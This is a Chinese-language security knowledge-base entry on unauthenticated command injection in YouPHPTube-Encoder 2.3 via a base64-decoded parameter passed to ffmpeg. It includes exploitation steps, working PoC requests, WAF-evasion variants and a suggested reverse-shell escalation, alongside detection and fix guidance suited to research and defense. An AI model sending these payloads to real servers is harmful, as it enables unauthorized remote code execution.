---
id: web-php-rce-youphptube-encoder-base64url-ffmpeg-command-injection
title: YouPHPTube-Encoder 2.3 未授权命令注入：base64Url 解码后拼进 ffmpeg 命令（getImage/getImageMP4/getSpiritsFromVideo，CVE-2019-5127/5128/5129）
type: scenario
domain: web
path: web/php/rce
technique: youphptube-encoder-base64url-ffmpeg-command-injection
tags:
- youphptube
- php
- command-injection
- ffmpeg
- rce
- unauth
- cve-2019-5127
- cve-2019-5128
- cve-2019-5129
cve:
- CVE-2019-5127
- CVE-2019-5128
- CVE-2019-5129
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: YouPHPTube-Encoder 2.3
verification:
  verified_by: V1247
  verified_at: '2026-12-14T12:02:42+08:00'
  notes: 已对照原文核对：三个入口 base64_decode($_GET['base64Url'])、format 分支 ffmpeg 命令模板（getImageMP4/getSpiritsFromVideo 的 $url 双引号包裹、getImage.php 88 行 exec 拼接）、三条 PoC 的 base64 编码与 NVD 描述、版本 2.3 均与原文一致；原文未附执行结果截图，未实机复现。
url: /docs/web/php/rce/web-php-rce-youphptube-encoder-base64url-ffmpeg-command-injection/
draft: false
kb_aliases:
- CVE-2019-5127
- CVE-2019-5128
- CVE-2019-5129
- YouPHPTube Encoder RCE
- base64Url 命令注入
- ffmpeg -i 参数注入
---

## 一句话结论

YouPHPTube-Encoder 2.3 的 `objects/getImage.php`、`getImageMP4.php`、`getSpiritsFromVideo.php` 都把 GET 参数 `base64Url` 做 base64 解码后当作视频地址拼进 ffmpeg 命令行并 `exec()`，未做 `escapeshellarg`/`escapeshellcmd` 过滤；未授权攻击者把反引号包裹的命令 base64 编码后传入，即可执行任意系统命令（CVE-2019-5127 / CVE-2019-5128 / CVE-2019-5129）。

## 原理

- 三个入口的第一段逻辑相同：`$url = base64_decode($_GET['base64Url']);`，解码后的值直接作为视频 URL 使用。
- 按 `format` 参数选择分支拼接 ffmpeg 命令：
  - `getImage.php`（约 34–52 行）png 分支：`ffmpeg -i {$url} -f image2 -s 400x225 -vframes 1 -y {$destination}`；jpg/gif 分支同理（gif 多一步调色板）。
  - `getImageMP4.php`（约 31 行）jpg 分支：`ffmpeg -ss {$duration} -i "{$url}" -f image2 -s 400x225 -vframes 1 -y {$destination}`。
  - `getSpiritsFromVideo.php`（约 49 行）：`ffmpeg -i "{$url}" -vf fps=1/{$step} -s {$tileWidth}x{$tileHeight} {$dirname}out%03d.png`。
- 拼接结果赋给 `$exec`/`$cmd` 后由 `exec()` 执行（getImage.php 约 88 行 `$cmd = "{$exec} &> /dev/null &"; exec($cmd);`）。命令由 `/bin/sh -c` 解释，`$url` 中的反引号、`$()`、`;` 等元字符生效。
- 用反引号注入的原因：getImageMP4/getSpiritsFromVideo 中 `$url` 被双引号包裹，反引号在双引号内仍会做命令替换；getImage.php 虽不加引号，同一 payload 也成立。命令替换在 ffmpeg 启动前完成，ffmpeg 随后可能因输入无效报错，不影响命令已执行。
- base64 只是传输编码，解码后原样进入 shell，不构成过滤；漏洞根因是“用户可控字符串拼进 shell 命令”。

## 触发条件

- 目标部署 YouPHPTube-Encoder 2.3（YouPHPTube 的编码器插件），`objects/getImage.php`、`getImageMP4.php`、`getSpiritsFromVideo.php` 可未授权访问。
- PHP `exec()` 可用，服务器已安装 ffmpeg（插件运行前提）。
- 需要落地/回连时目标可写文件或可出网。

## 利用步骤

1. 构造命令并用反引号包裹（如 `` `id` ``、`` `echo test | tee -a /tmp/x` ``），整体 base64 编码。
2. 发送 `GET /YouPHPTube-Encoder/objects/getImage.php?base64Url=<b64>&format=png`；`getImageMP4.php`、`getSpiritsFromVideo.php` 同理，`format=jpg`。
3. 命令在 ffmpeg 执行前被 shell 替换执行；用 `tee` 写文件或带外通道确认结果，再换反弹 shell。

## PoC

```bash
# CVE-2019-5127（getImage.php）
echo -n '`echo test | tee -a kumamon.fun`' | base64
# YGVjaG8gdGVzdCB8IHRlZSAtYSBrdW1hbW9uLmZ1bmA=
GET /YouPHPTube-Encoder/objects/getImage.php?base64Url=YGVjaG8gdGVzdCB8IHRlZSAtYSBrdW1hbW9uLmZ1bmA=&format=png

# CVE-2019-5128（getImageMP4.php）/ CVE-2019-5129（getSpiritsFromVideo.php）
echo -n '`echo 123 | tee -a thissystemhavebeenexploited1234`' | base64
# YGVjaG8gMTIzIHwgdGVlIC1hIHRoaXNzeXN0ZW1oYXZlYmVlbmV4cGxvaXRlZDEyMzRg
GET /YouPHPTube-Encoder/objects/getImageMP4.php?base64Url=YGVjaG8gMTIzIHwgdGVlIC1hIHRoaXNzeXN0ZW1oYXZlYmVlbmV4cGxvaXRlZDEyMzRg&format=jpg
GET /YouPHPTube-Encoder/objects/getSpiritsFromVideo.php?base64Url=YGVjaG8gMTIzIHwgdGVlIC1hIHRoaXNzeXN0ZW1oYXZlYmVlbmV4cGxvaXRlZDEyMzRg&format=jpg
```

## 变体与关联

- 三个 CVE 是同一根因（`base64Url` → ffmpeg 命令拼接 → exec）在三个文件中的入口，`format`/`duration` 等分支只改变 ffmpeg 参数模板；一处被修复不代表其他入口安全。
- 变体：反引号被 WAF 拦截时可尝试 `$()` 或分号（需适配引号与拼接位置）；注入位置在 `-i` 参数前后均可。
- 关联：其他 ffmpeg 命令拼接注入场景见 [[web-php-rce-thumb-ffmpeg-rtsp-transport-command-injection]]（产品与注入参数不同，机制同类）。
- 边界：ffmpeg 未安装或 `exec` 被禁用时命令不会执行；原文称官方当时未修复，利用前确认实际版本。

## 检测与防御

- 检测：`base64Url` 解码后含反引号、`$()`、`;`、`|` 等 shell 元字符；Web 用户启动的 ffmpeg 进程参数异常；`objects/getImage*.php`、`getSpiritsFromVideo.php` 的未授权访问日志。
- 修复：对 `$url` 使用 `escapeshellarg()`；改用 `proc_open`/`exec` 的数组形式传参，避免经 shell；限制 ffmpeg 输入协议（仅允许 http/https/本地文件）。
- 加固：编码器接口增加鉴权；`disable_functions` 禁用 `exec` 等；WAF 拦截 base64Url 中的编码后元字符（解码后检查）。
